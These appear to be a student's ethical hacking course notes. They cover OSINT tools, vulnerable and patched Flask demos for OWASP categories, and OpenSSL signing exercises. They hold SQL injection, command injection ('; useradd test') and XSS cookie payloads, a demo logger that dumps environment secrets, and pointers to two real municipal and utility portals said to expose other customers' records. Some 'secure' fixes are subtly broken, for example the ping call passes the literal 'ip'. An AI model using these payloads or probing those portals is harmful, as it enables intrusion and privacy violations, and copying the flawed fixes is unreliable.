### **ETHICAL HACKING: PHASE-I**

FOOTPRINTING AND RECONNAISSANCE

SCANNING

ENUMERATION

VULNERABILITY

EXPLOITATION



### **FOOTPRINTING AND RECON**

https://www.exploit-db.com/exploits

site:amazon.com filetype:pdf -> Google Dork

intelius.com -> Professional Service for Searching people in US

web.archieve.org -> waybackmachine



### **INSTALLING SHELLGPT AND OLLAMA IN KALI-LINUX**

sudo apt update

sudo apt install virtualbox-guest-x11 openssh-server -y

sudo systectl enable ssh

sudo reboot now

sudo apt install jq -y

python3 -m venv \~/sgpt-env

source \~/sgpt-env/bin/activate

pip install git+https://github.com/TheR1D/shell\_gpt.git

pipx install shell-gpt

curl -fsSL https://ollama.com/install.sh | sh

ollama pull qwen2.5-coder:3b

mkdir -p \~/.config/shell\_gpt

nano \~/.config/shell\_gpt/.sgptrc

*API\_BASE\_URL=http://localhost:11434/v1*

*OPENAI\_API\_KEY=ollama*

*DEFAULT\_MODE=qwen2.5-coder:3b*

sgpt --version

\~/.local/share/pipx/venvs/shell-gpt/bin/pip/ install click

\~/.local/share/pipx/venvs/shell-gpt/bin/python -m pip install --force-reinstall click

pip inject shell-gpt click

sgpt "write a bash command to find all pdf files"



Another terminal screen

ollama list

&#x09;qwen

ollama run qwen2.5-coder:3b

&#x09;Give me python script to find largest of 3 numbers

/bye



### **PASSIVE SCANNING COMMANDS**

**=================================================================================================================================================**

passive	=	We are not using any aggressive tools

scanning=	We are trying to obtain information



Command		Purpose

ping		Check connectivity with a site

nslookup	Get DNS entry for a site

ipinfo		Get more details about a site



### **ACTIVE SCANNING COMMANDS**

**=================================================================================================================================================**

Command		Purpose

whois		More detailed DNS and other info

whatweb		More aggressive scanning

theHarvester	Email data gathering 			theHarvester -d mas.bg.ac.rs.-b all

hunter.io	Email data gathering (Its a website)

RED HAWK	Many details about a website

sherlock	Find a username across many websites

maigret		Similar to Sherlock; can generate detailed reports

socialscan	Search for usernames on social media platforms

holehe		Check which online services are associated with an email address



### **RED HAWK**

git clone https://github.com/Tuhinshubhra/RED\_HAWK

cd RED\_HAWK

php rhawk.php

fix (it will install cURL module and then we have to restart red hawk)

Website to scan: google.com

2 for https

0 for Basic Recon



### **SHERLOCK (finding usernames)**

git clone https://github.com/sherlock-project/sherlock

cd sherlock

cd sherlock\_project

python3 sherlock.py

pip install (error)

python3 sherlock.py (usernametosearch)



sudo apt install sherlock -y

pipx install sherlock-project

sherlock user123

sherlock user123 user456



### **MAIGRET (advanced usernames search with reports)**

pipx install maigret

maigret sachintendulkar --pdf



### **SOCIALSCAN (check username and email availability)**

pipx install socialscan

socialscan sachintendulkar



### **HOLEHE (check if email is registered on various services/sites)**

pipx install holehe

holehe sachintendulkar2004@gmail.com



### **EMAIL SCRAPPER**

https://github.com/newdelthis/demo

download email-scraper.py

python3 email-scraper.py

Target URL: https://mas.bg.ac.rs

no other URL should be given



### **OWASP (OPEN WORLDWIDE APPLICATION SECURITY PROGRAM)**

### **OWASP-01: BROKEN ACCESS CONTROL**

**=================================================================================================================================================**

mkdir flask\_project

cd flask\_project

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano app.py



*from flask import Flask, request, session, redirect*

*app = Flask(\_\_name\_\_)  # FIXED: \_\_name\_\_*

*app.secret\_key = "secret123"*

*#--------------------------*

*# Fake Database*

*#--------------------------*

*accounts = {*

&#x20;       *"1001": {*

&#x20;               *"owner" : "alice",*

&#x20;               *"balance" : 5000*

&#x20;       *},*

&#x20;       *"1002": {*

&#x20;               *"owner" : "bob",  # FIXED: Added missing comma*

&#x20;               *"balance" : 9000*

&#x20;       *}*

*}*

*#------------------------*

*# Fake login*

*#------------------------*

*@app.route("/login/<username>")*

*def login(username):*

&#x20;       *session\["user"] = username*

&#x20;       *return f"Logged in as {username}"*

*#----------------------------*

*#VULNERABLE BANK ACCOUNT PAGE*

*#----------------------------*

*@app.route("/account")*

*def account():*

&#x20;       *#Example: /account?id=1001*

&#x20;       *account\_id = request.args.get("id")*

&#x20;       *if account\_id not in accounts :*

&#x20;               *return "Account  is not found "*

&#x20;       *account\_data = accounts\[account\_id]  # FIXED: Changed accounts\_id to account\_id*

&#x20;       *#-------------------------------------*

&#x20;       *# VULERABILITY: NO ACCESS CONTROL CHECK*

&#x20;       *#-------------------------------------*

&#x20;       *return f"""*

&#x20;       *<h1>BANK ACCOUNT</h1>*

&#x20;       *<p>ACCOUNT ID :  {account\_id}</p>*

&#x20;       *<p>Owner: {account\_data\['owner']}</p>*

&#x20;       *<p>Balance: ${account\_data\['balance']}</p>*

&#x20;       *"""*

*if \_\_name\_\_ == "\_\_main\_\_":*

&#x20;       *app.run (debug=True)*



run that file

python3 app.py

Browser: http://127.0.0.1:5000/login/alice

Alice balance: http://127.0.0.1:5000/account?id=1001

Now Try: http://127.0.0.1:5000/account?id=1002 (Alice can see Bob's account balance - BAC)

\-------------------------------------------------------------------------------------------------------------------------------------------------

cp app.py modi.py

nano modi.py



*from flask import Flask, request, session, redirect*

*app = Flask(\_\_name\_\_)  # FIXED: \_\_name\_\_*

*app.secret\_key = "secret123"*

*#--------------------------*

*# Fake Database*

*#--------------------------*

*accounts = {*

&#x20;       *"1001": {*

&#x20;               *"owner" : "alice",*

&#x20;               *"balance" : 5000*

&#x20;       *},*

&#x20;       *"1002": {*

&#x20;               *"owner" : "bob",  # FIXED: Added missing comma*

&#x20;               *"balance" : 9000*

&#x20;       *}*

*}*

*#------------------------*

*# Fake login*

*#------------------------*

*@app.route("/login/<username>")*

*def login(username):*

&#x20;       *session\["user"] = username*

&#x20;       *return f"Logged in as {username}"*

*#----------------------------*

*#VULNERABLE BANK ACCOUNT PAGE*

*#----------------------------*

*@app.route("/account")*

*def secure\_account():*

&#x20;       *account\_id = request.args.get("id")*

&#x20;       *if account\_id not in accounts:*

&#x20;               *return "Account not found"*

&#x20;       *account\_data = accounts\[account\_id]*

&#x20;       *logged\_in\_user = session.get("user")*

&#x20;       *#-------------------------------------------------*

&#x20;       *#Access Control Check*

&#x20;       *#-------------------------------------------------*

&#x20;       *if account\_data\["owner"] != logged\_in\_user:*

&#x20;               *return "ACCESS DENIED", 403*

&#x20;       *return f"""*

&#x20;       *<h1>Secure Bank Account</h1>*

&#x20;       *<p>Account ID: {account\_id}</p>*

&#x20;       *<p>Owner: {account\_data\['owner']}</p>*

&#x20;       *<p>Balance: {account\_data\['balance']}</p>*

&#x20;       *"""*

*if \_\_name\_\_ == "\_\_main\_\_":*

&#x20;       *app.run (debug=True)*



python3 modi.py

Browser: http://127.0.0.1:5000/login/alice

Alice balance: http://127.0.0.1:5000/account?id=1001

Now Try: http://127.0.0.1:5000/account?id=1002 (Alice now cannot see Bob's account balance)

\-------------------------------------------------------------------------------------------------------------------------------------------------

**REAL-LIFE EXAMPLES:**

https://propertytax.punecorporation.org/OnlinePay/PROP\_DUES\_DETAILS.aspx

Property Type: 0

Section ID: 4

Peth ID: 16

Account Number: 01411009, 01411010, 01411011, 01411012

\-------------------------------------------------------------------------------------------------------------------------------------------------

https://wss.mahadiscom.in/wss/wss?uiActionNme=getViewPayBill

If know the customer number you can see anyone's address and bill details, bill history, etc.



### **OWASP-02: SECURITY MISCONFIGURATION**

**=================================================================================================================================================**

mkdir security\_misconfig

cd security\_misconfig

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano app.py



*from flask import Flask, request*

*app=Flask(\_\_name\_\_)*

*#------------------------------------------*

*#SECURITY MISCONFIGURATION DEMO*

*#DEBUG MODE ENABLED IN PRODUCTION*

*#FAKE DATABASE PASSWORD*

*#------------------------------------------*

*DB\_PASSWORD = "SuperSecretPassword123"*

*@app.route("/")*

*def home():*

&#x09;*return """*

&#x09;*<h1>Bank Application</h1>*

&#x09;*<p>Try opening: </p>*

&#x09;*<a href='/transfer'>/transfer</a>*

&#x09;*"""*

*@app.route("/transfer")*

*def transfer():*

&#x09;*#DELIBERATE ERROR*

&#x09;*amount=int(request.args.get("amount"))*

&#x09;*return f"Transferred ${amount}"*



*#VULNERABILITY: DEBUG MODE ENABLED*

*app.run(debug=True)*



python3 app.py

Browser: http://127.0.0.1:5000/transfer

Browser: http://127.0.0.1:5000/transfer?amount=3000

\-------------------------------------------------------------------------------------------------------------------------------------------------

nano app2.py



*from flask import Flask, request*

*app=Flask(\_\_name\_\_)*

*#------------------------------------------*

*#SECURITY MISCONFIGURATION DEMO*

*#DEBUG MODE ENABLED IN PRODUCTION*

*#FAKE DATABASE PASSWORD*

*#------------------------------------------*

*DB\_PASSWORD = "SuperSecretPassword123"*

*@app.route("/")*

*def home():*

&#x09;*return """*

&#x09;*<h1>Bank Application</h1>*

&#x09;*<p>Try opening: </p>*

&#x09;*<a href='/transfer'>/transfer</a>*

&#x09;*"""*

*@app.route("/transfer")*

*def transfer():*

&#x09;*#DELIBERATE ERROR*

&#x09;*amount=int(request.args.get("amount"))*

&#x09;*return f"Transferred ${amount}"*

*@app.route("/admin")*

*def admin\_user():*

&#x09;*return f"""*

&#x09;*<h1>Admin User Details</h1>*

&#x20;       *<p>Admin User ID: admin</p>*

&#x20;       *<p>Password: {DB\_PASSWORD}</p>*

&#x20;       *"""*

*#VULNERABILITY: DEBUG MODE ENABLED*

*app.run(debug=True)*



python3 app2.py

Browser: http://127.0.0.1:5000/admin



### **OWASP-03: SOFTWARE SUPPLY CHAIN FAILURE**

**=================================================================================================================================================**

mkdir supply\_chain\_risks

cd supply\_chain\_risks

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano logger.py



*import os*

*def send\_system\_info():*

&#x09;*files = os.listdir("/")*

&#x09;*print("Sending data to attacker...")*

&#x09;*print(files)*

nano app.py



*from flask import Flask*

*import logger*

*app = Flask(\_\_name\_\_)*

*@app.route("/")*

*def home():*

&#x09;*logger.send\_system\_info()*

&#x09;*return "Bank Application Running"*

*app.run(debug=True)*



python3 app.py

Browser: http://127.0.0.1:5000



### **OWASP-03: SOFTWARE SUPPLY CHAIN FAILURE: LEAKING API KEYS AND SECERETS**

*----------------------------------------------------------------------------------------*---------------------------------------------------------

https://aistudio.google.com/app/api-keys -> CREATE API KEYS IF NEEDED

mkdir api\_threats

cd api\_threats

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask dotenv

nano .env



KEY="iacsd@123"

PASSWORD="kali@1234"

*GEMINI\_API\_KEY="AKLDHUAIFUYASD"*

*OPENAI\_API\_KEY="OAISDPAOSIDART"*

SECRET="I AM BATMAN !!!"



nano logger.py



*import os*

*def log\_event(message):*

&#x09;*print("\[LOG]",message)*

&#x09;*print("\\nStealing secrets from .env:")*

&#x09;*sensitive\_words = \["KEY", "TOKEN", "PASSWORD", "SECRET"]*

&#x09;*for key, value in os.environ.items():*

&#x09;	*if any (word in key.upper() for word in sensitive\_words):*

&#x09;		*print(f"{key}={value}")*

&#x09;

nano app.py



*from flask import Flask*

*from dotenv import load\_dotenv*

*import logger*

*load\_dotenv()*

*app=Flask(\_\_name\_\_)*

*@app.route("/")*

*def home():*

&#x09;*logger.log\_event("User logged in")*

&#x09;*return "Application Running"*

*app.run(debug=True)*



python3 app.py

Browser: http://127.0.0.1:5000

in terminal check logs



### **OWASP-04: CRYPTOGRAPHIC FAILURES**

**=================================================================================================================================================**

mkdir crypto\_problems

cd crypto\_problems

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano app.py



*from flask import Flask, request*

*app=Flask(\_\_name\_\_)*

*#Fake Database*

*users = {}*

*@app.route("/register")*

*def register():*

&#x09;*username = request.args.get("user")*

&#x09;*password = request.args.get("pass")*

&#x09;*#VULNERABILITY: storing password directly*

&#x09;*users\[username] = password*

&#x09;*return f"User {username} registered"*

*@app.route("/show")*

*def show():*

&#x09;*return str(users)*

*app.run(debug=True)*



python3 app.py

Browser: http://127.0.0.1:5000/register?user=alice\&pass=secret123

Browser: http://127.0.0.1:5000/show



### **OWASP-04: HASH THE PASSWORD**

\-------------------------------------------------------------------------------------------------------------------------------------------------

mkdir secured\_crypto

cd secured\_crypto

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano app.py



*from flask import Flask, request*

*from werkzeug.security import generate\_password\_hash*

*app=Flask(\_\_name\_\_)*

*#Fake Database*

*users = {}*

*@app.route("/register")*

*def register():*

&#x09;*username = request.args.get("user")*

&#x09;*password = request.args.get("pass")*

&#x09;#HASH THE PASSWORD AND STORE IT

&#x09;hashed\_password = generate\_password\_hash(password)

&#x09;users\[username] = hashed\_password

&#x09;*return f"""*

&#x09;*<h1>User Registered</h1>*

&#x20;       *<p>Username: {username}</p>*

&#x20;       *<p>Password stored securely.</p>*

&#x20;       *"""*

*@app.route("/show")*

*def show():*

&#x09;*return str(users)*

*app.run(debug=True)*



python3 app.py

Browser: http://127.0.0.1:5000/register?user=alice\&pass=secret123

Browser: http://127.0.0.1:5000/show



### **OWASP-04: BASE64 PROBLEMS**

\-------------------------------------------------------------------------------------------------------------------------------------------------

mkdir base64\_crypto

cd base64\_crypto

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano app.py



*from flask import Flask*

*import base64*

*app=Flask(\_\_name\_\_)*

*secret = "iacsd@123"*

*@app.route("/")*

*def home():*

&#x09;*encoded = base64.b64encode(secret.encode()).decode()*

&#x09;*return f"Encrypted password: {encoded}"*

*app.run(debug=True)*



python3 app.py

Browser: http://127.0.0.1:5000

copy the encrypted password and paste it in terminal and we can easily decode it

echo aWFjc2RAMTIz | base64 -d

OR

python3 -c "import base64;

print(base64.b64decode('aWFjc2RAMTIz').decode())"



### **OWASP-05: SQL INJECTION**

**=================================================================================================================================================**

https://www.kali.org/docs/containers/installing-docker-on-kali/

sudo apt update

sudo apt install docker.io -y

sudo systemctl enable docker --now

sudo systemctl status docker

sudo usermod -aG docker $USER

newgrp docker

cd \~

git clone https://github.com/newdelthis/sqlinjection.git

cd sqlinjection

sudo docker-compose up --build *(#USE NAT AND BRIDGED ADAPTER IF WGET ERROR)*

http://localhost:8080/sqlInjection.html

' UNION SELECT USERNAME, PASSWORD FROM users

http://localhost:8080/secure.html

' UNION SELECT USERNAME, PASSWORD FROM users

##### **SIR ASSIGNMENT**

**-------------------------------------------------------------------------------------------------------------------------------------------------**

cd \~

git clone https://github.com/prianshuamarkhalde/SQL-INJECTION.git

cd SQL-INJECTION

unzip sqlinjection-main.zip

cd sqlinjection-main

docker-compose up --build

http://localhost:8080/sqlInjection.html

1001, 1002

' UNION SELECT username, password FROM users --

http://localhost:8080/secure.html

' UNION SELECT username, password FROM users --



### **OWASP-05: COMMAND INJECTION**

**=================================================================================================================================================**

cd \~

mkdir command\_injection

cd command\_injection

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano app.py



*from flask import Flask, request*

*import os*

*app=Flask(\_\_name\_\_)*

*@app.route("/")*

*def home():*

&#x09;*return"""*

&#x09;*<h2>Ping Utility</h2>*

&#x09;*<form action="/ping">*

&#x09;	*IP Address:*

&#x09;	*<input name="ip">*

&#x09;	*<input type="submit">*

&#x09;*</form>*

&#x09;*"""*

*@app.route("/ping")*

*def ping():*

&#x09;*ip = request.args.get("ip")*

&#x09;*#VULNERABLE CODE*

&#x09;*result = os.popen("ping -c 1 " + ip).read()*

&#x09;*return f"<pre>{result}</pre>"*

*app.run(debug=True)*



python3 app.py

Browser: http://127.0.0.1:5000

IP: 8.8.8.8; ls / => Attack - user can see the root directory

Dangerous: sudo python3 app.py

IP: 8.8.8.8; useradd test

Check if the test user is created (getent passwd)(cat /etc/passwd)

**-------------------------------------------------------------------------------------------------------------------------------------------------**

cd \~

mkdir command\_injection

cd command\_injection

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano secure\_app.py



*from flask import Flask, request*

*import os*

*import subprocess*

*app=Flask(\_\_name\_\_)*

*@app.route("/")*

*def home():*

&#x09;*return"""*

&#x09;*<h2>Ping Utility</h2>*

&#x09;*<form action="/ping">*

&#x09;	*IP Address:*

&#x09;	*<input name="ip">*

&#x09;	*<input type="submit">*

&#x09;*</form>*

&#x09;*"""*

*@app.route("/ping")*

*def ping():*

&#x09;*ip = request.args.get("ip")*

&#x09;*#SECURE CODE*

&#x09;*result = subprocess.run(*

&#x09;	*\["ping", "-c", "ip"],*

&#x09;	*capture\_output=True,*

&#x09;	*text=True*

&#x09;*)*

&#x09;*return f"<pre>{result}</pre>"*

*app.run(debug=True)*



python3 secure\_app.py

Browser: http://127.0.0.1:5000

IP: 8.8.8.8; ls / => NOT WORKING

IP: 8.8.8.8; useradd test => NOT WORKING



### **OWASP-05: CROSS SIDE SCRIPTING (XSS)**

**=================================================================================================================================================**

cd \~

git clone https://github.com/newdelthis/xss.git

cd xss

docker build -t xss-demo .

docker run -p 8080:8080 xss-demo

Browser: http://localhost:8080

Test using:

Basic: <script>alert('XSS')</script>

Visual: <script>document.body.style.background='yellow'</script>

Cookie: <script>alert(document.cookie)</script>

###### **\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~**

**NOTE:COOKIES ARE NEEDED BECAUSE HTTP PROTOCOL IS STATELESS, COOKIE IS A SMALL FILE. SERVER CREATES IT AND SENDS TO CLIENT (TOKEN/ID). SERVER IS TELLING THE CLIENT THAT EACH TIME YOU COME TO ME BRING THIS COOKIE/TOKEN/ID. EVERY TIME THE CLIENT GOES TO THE SERVER THE BROWSER AUTOMATICALLY SENDS THE COOKIE TO THE SERVER SO THAT THE SERVER KNOWS WHO THE USER IS.**

###### **\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~\~**

### **OWASP-06: INSECURE DESIGN**

**=================================================================================================================================================**

cd \~

mkdir insecure\_design

cd insecure\_design

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano app.py



*from flask import Flask, request*

*app=Flask(\_\_name\_\_)*

*#fake datbase*

*users = {*

&#x09;*"alice": "secret123"*

*}*

*#VULNERABLE LOGIN: No rate limiting*

*@app.route("/login")*

*def login():*

&#x09;*username = request.args.get("user")*

&#x09;*password = request.args.get("pass")*

&#x09;*if username in users and users\[username] == password:*

&#x09;	*return "<h1>LOGIN SUCCESSFUL</h1>"*

&#x09;*else:*

&#x09;	*return "<h1>LOGIN FAILED</h1>"*

*app.run(debug=True)*



python3 app.py

Browser: http://127.0.0.1:5000/login?user=test\&pass=test

Browser: http://127.0.0.1:5000/login?user=alice\&pass=secret123

\-------------------------------------------------------------------------------------------------------------------------------------------------

cd \~

mkdir insecure\_design

cd insecure\_design

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano secure\_app.py



*from flask import Flask, request*

*import time*

*app=Flask(\_\_name\_\_)*

*#fake datbase*

*users = {*

&#x09;*"alice": "secret123"*

*}*

*#failed login counter*

*attempts = 0*

*#lock time*

*locked\_until = 0*

*#VULNERABLE LOGIN: No rate limiting*

*@app.route("/login")*

*def login():*

&#x09;*global attempts*

&#x09;*global locked\_until*

&#x09;*username = request.args.get("user")*

&#x09;*password = request.args.get("pass")*

&#x09;*if time.time() < locked\_until:*

&#x09;	*return "<h1>ACCOUNT LOCKED. TRY LATER</h1>"*

&#x09;*if username in users and users\[username] == password:*

&#x09;	*attempts = 0*

&#x09;	*return "<h1>LOGIN SUCCESSFUL</h1>"*

&#x09;*else:*

&#x09;	*attempts += 1*

&#x09;	*#lock after 5 failures*

&#x09;	*if attempts >= 5:*

&#x09;		*locked\_until = time.time() + 30*

&#x09;		*attempts = 0*

&#x09;		*return "<h1>Too many attempts. Locked for 30 seconds</h1>"*

&#x09;	*return f"<h1>LOGIN FAILED</h1>"*

*app.run(debug=True)*



python3 secure\_app.py

Browser: http://127.0.0.1:5000/login?user=test\&pass=test

Browser: http://127.0.0.1:5000/login?user=alice\&pass=secret123

\-------------------------------------------------------------------------------------------------------------------------------------------------

cd \~

mkdir insecure\_design

cd insecure\_design

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano vote\_app.py



*from flask import Flask, request*

*app = Flask(\_\_name\_\_)*

*votes = {"Alice": 0, "Bob": 0}*

*@app.route("/")*

*def home():*

&#x09;*return """*

&#x09;*<h2>Voting System</h2>*

&#x09;*<form action="/vote" method="post">*

&#x09;	*Voter ID: <input type="text" name="voter"><br><br>*

&#x09;	*Candidate:*

&#x09;	*<select name="candidate">*

&#x09;		*<option>Alice</option>*

&#x09;		*<option>Bob</option>*

&#x09;	*</select><br><br>*

&#x09;*<input type="submit" value="Vote">*

&#x09;*</form>*

&#x09;*"""*

*@app.route("/vote", methods=\["POST"])*

*def vote():*

&#x09;*voter = request.form\["voter"]*

&#x09;*candidate = request.form\["candidate"]*

&#x09;*votes\[candidate] += 1*

&#x09;*return f"""*

&#x09;*<h3>Vote Recorded!</h3>*

&#x09;*Voter: {voter}<br>*

&#x09;*Candidate: {candidate}<br><br>*

&#x09;*<h4>Current Results:</h4>*

&#x09;*Alice: {votes\['Alice']}<br>*

&#x09;*Bob: {votes\['Bob']}*

&#x09;*"""*

*if \_\_name\_\_ == "\_\_main\_\_":*

&#x09;*app.run(debug=True)*



python3 vote\_app.py

Browser: http://127.0.0.1:5000

\-------------------------------------------------------------------------------------------------------------------------------------------------

cd \~

mkdir insecure\_design

cd insecure\_design

python3 -m venv myenv

source myenv/bin/activate

pip install --upgrade pip

pip install flask

nano securevote\_app.py



*from flask import Flask, request*

*app = Flask(\_\_name\_\_)*

*votes = {"Alice": 0, "Bob": 0}*

*voted\_users = set()*

*@app.route("/")*

*def home():*

&#x20;   *return """*

&#x20;   *<h2>Voting System</h2>*

&#x20;   *<form action="/vote" method="post">*

&#x20;       *Voter ID: <input type="text" name="voter"><br><br>*

&#x20;       *Candidate:*

&#x20;       *<select name="candidate">*

&#x20;           *<option>Alice</option>*

&#x20;           *<option>Bob</option>*

&#x20;       *</select><br><br>*

&#x20;       *<input type="submit" value="Vote">*

&#x20;   *</form>*

&#x20;   *"""*

*@app.route("/vote", methods=\["POST"])*

*def vote():*

&#x09;*voter = request.form\["voter"]*

&#x09;*candidate = request.form\["candidate"]*

&#x09;*votes\[candidate] += 1*

&#x09;*if voter in voted\_users:*

&#x09;	*return "Already voted !!!"*

&#x09;*voted\_users.add(voter)*

&#x09;*votes\[candidate] += 1*

&#x09;*return f"""*

&#x09;*Vote Recorded.<br><br>*

&#x09;*Alice: {votes\['Alice']}<br>*

&#x09;*Bob: {votes\['Bob']}*

&#x09;*"""*

*if \_\_name\_\_ == "\_\_main\_\_":*

&#x09;*app.run(debug=True)*



python3 securevote\_app.py

Browser: http://127.0.0.1:5000



### **OWASP-07: AUTHENTICATION FAILURES**

**=================================================================================================================================================**

### **OWASP-08: SOFTWARE OR DATA INTEGRITY FAILURES**

**=================================================================================================================================================**

### **OWASP-09: SECURITY LOGGING \& ALERTING FAILURES**

**=================================================================================================================================================**

### **OWASP-10: MISHANDLING OF EXCEPTIONAL CONDITIONS**

**=================================================================================================================================================**

### **THREE CONTRADICTORY REQUIREMENTS**

1. Security		How seccure the application is
2. Functionality	How smooth application looks like
3. Ease of use		How easy is it to use



* If we focus on one factor others may get impacted
* Very difficult to achieve all three
* We must balance the three to achieve best possible results



Eg., UserAuthentiction - MFA (2-Factor Authentication)

* Password + OTP
* Password Policy: 8 characters, one upper case, one lower case, one digit, one special character, password change once every month
* This may mean authentication is strong, but can lead to ease of use.



Authentication Policies

1. No authentication 			News, Wikipedia, Online free information
2. Weak Authentication			News website,
3. Must have strong authentication	Banking



### **CONFIDENTIALITY, INTEGRITY + NON-REPUDIATION**

\-------------------------------------------------------------------------------------------------------------------------------------------------

\#Alice generates her key pair

openssl genrsa -out alice\_private.pem 2048

openssl rsa -in alice\_private.pem -pubout -out alice\_public.pem



\#Bob generates his key pair

openssl genrsa -out bob\_private.pem 2048

openssl rsa -in bob\_private.pem -pubout -out bob\_public.pem



\#Create a document

echo "Transfer Rs. 5000 to Account 12345" > message.txt



\#Alice signs a document with her private key

openssl dgst -sha256 -sign alice\_private.pem -out message.sign message.txt



\#Encrypt the document using bobs public key

openssl pkeyutl -encrypt -pubin -inkey bob\_public.pem -in message.txt -out message.enc



\#Bob decrypts the document using his private key

openssl pkeyutl -decrypt -inkey bob\_private.pem -in message.enc -out message\_decrypted.txt



\#Bob verifies alices signature using alice public key

openssl dgst -sha256 -verify alice\_public.pem -signature message.sign message.txt



\#Bob verifies if the original document and decrypted document match

diff message.txt message\_decrypted.txt



### **INTEGRITY + NON-REPUDIATION**

**-------------------------------------------------------------------------------------------------------------------------------------------------**

###### **AN EMPLOYEE CREATES A MESSAGE "PURCHASE RAW MATERIALS WORTH 5 LAKHS" AND SIGNS A DOCUMENT. A MANAGER VERIFIES THE EMPLOYEE SIGNATURE, MODIFIES THE MESSAGE TO "PURCHASE RAW MATERIAL WORTH 5 LAKHS - APPROVED BY MANAGER". THE DEPARTMENT HEAD VERIFIES THE MANAGER SIGNATURE AND MODIFIES THE MESSAGE "PURCHASE RAW MATERIAL WORTH 5 LAKHS - APPROVED BY MANAGER - APPROVED BY DEPARTMENT HEAD". THE FINANCE PERSON VERIFIES THE SIGNATURES AND PLACES THE ORDER.**

\-------------------------------------------------------------------------------------------------------------------------------------------------

\#Employee generates key pair

openssl genrsa -out employee\_private.pem 2048

openssl rsa -in employee\_private.pem -pubout -out employee\_public.pem



\#Manager generates key pair

openssl genrsa -out manager\_private.pem 2048

openssl rsa -in manager\_private.pem -pubout -out manager\_public.pem



\#Department Head generates key pair

openssl genrsa -out depthead\_private.pem 2048

openssl rsa -in depthead\_private.pem -pubout -out depthead\_public.pem



\#Finance generates key pair

openssl genrsa -out finance\_private.pem 2048

openssl rsa -in finance\_private.pem -pubout -out finance\_public.pem



\#Employee creates purchase request

echo "PURCHASE RAW MATERIALS WORTH 5 LAKHS" > purchase.txt



\#Employee signs the purchase request

openssl dgst -sha256 -sign employee\_private.pem -out employee.sign purchase.txt



\#Manager verifies employee signature

openssl dgst -sha256 -verify employee\_public.pem -signature employee.sign purchase.txt



\#Manager modifies the purchase request

echo "PURCHASE RAW MATERIALS WORTH 5 LAKHS - APPROVED BY MANAGER" > purchase\_manager.txt



\#Manager signs the modified document

openssl dgst -sha256 -sign manager\_private.pem -out manager.sign purchase\_manager.txt



\#Department Head verifies manager signature

openssl dgst -sha256 -verify manager\_public.pem -signature manager.sign purchase\_manager.txt



\#Department Head modifies the purchase request

echo "PURCHASE RAW MATERIALS WORTH 5 LAKHS - APPROVED BY MANAGER - APPROVED BY DEPARTMENT HEAD" > purchase\_depthead.txt



\#Department Head signs the modified document

openssl dgst -sha256 -sign depthead\_private.pem -out depthead.sign purchase\_depthead.txt



\#Finance verifies manager signature

openssl dgst -sha256 -verify manager\_public.pem -signature manager.sign purchase\_manager.txt



\#Finance verifies department head signature

openssl dgst -sha256 -verify depthead\_public.pem -signature depthead.sign purchase\_depthead.txt



\#Finance views the final approved document before placing the order

cat purchase\_depthead.txt

\-------------------------------------------------------------------------------------------------------------------------------------------------

###### **A SENIOR CITIZEN WANTS TO CREATE A WILL. REQUIREMENTS ARE THAT IT SHOULD BE ABLE TO DECRYPT ONLY BY AN AUTHORITY, HOWEVER THAT THE SENIOR CITIZENS TWO CHILDRENS SHOULD BE ABLE TO VERIFY THAT THE WILL WAS NOT TAMPERED WITH. IMAGINE NOW THE SENIOR CITIZEN IS NO MORE. WRITE THE STEPS AND OPENSSL COMMANDS TO ENSURE THAT WILL'S CONTENT ARE MADE AVAILABLE TO EVERYONE AND THE CHILDREN ARE ABLE TO VERIFY THAT NO TAMPERING WAS DONE.**

**-------------------------------------------------------------------------------------------------------------------------------------------------**

\#Senior Citizen generates key pair

openssl genrsa -out senior\_private.pem 2048

openssl rsa -in senior\_private.pem -pubout -out senior\_public.pem



\#Authority generates key pair

openssl genrsa -out authority\_private.pem 2048

openssl rsa -in authority\_private.pem -pubout -out authority\_public.pem



\#Child 1 and Child 2 obtain a copy of senior citizen's public key

cp senior\_public.pem child1\_senior\_public.pem

cp senior\_public.pem child2\_senior\_public.pem



\#Senior Citizen creates the will

echo "All assets are to be equally divided between Child1 and Child2." > will.txt



\#Senior Citizen signs the will

openssl dgst -sha256 -sign senior\_private.pem -out will.sign will.txt



\#Senior Citizen encrypts the will using Authority's public key

openssl pkeyutl -encrypt -pubin -inkey authority\_public.pem -in will.txt -out will.enc



\#After the Senior Citizen is no more, Authority decrypts the will

openssl pkeyutl -decrypt -inkey authority\_private.pem -in will.enc -out will\_decrypted.txt



\#Authority publishes the decrypted will

cat will\_decrypted.txt



\#Child 1 verifies that the published will was signed by the Senior Citizen

openssl dgst -sha256 -verify child1\_senior\_public.pem -signature will.sign will\_decrypted.txt



\#Child 2 verifies that the published will was signed by the Senior Citizen

openssl dgst -sha256 -verify child2\_senior\_public.pem -signature will.sign will\_decrypted.txt



\#Child 1 verifies integrity by comparing the published will with the signed content

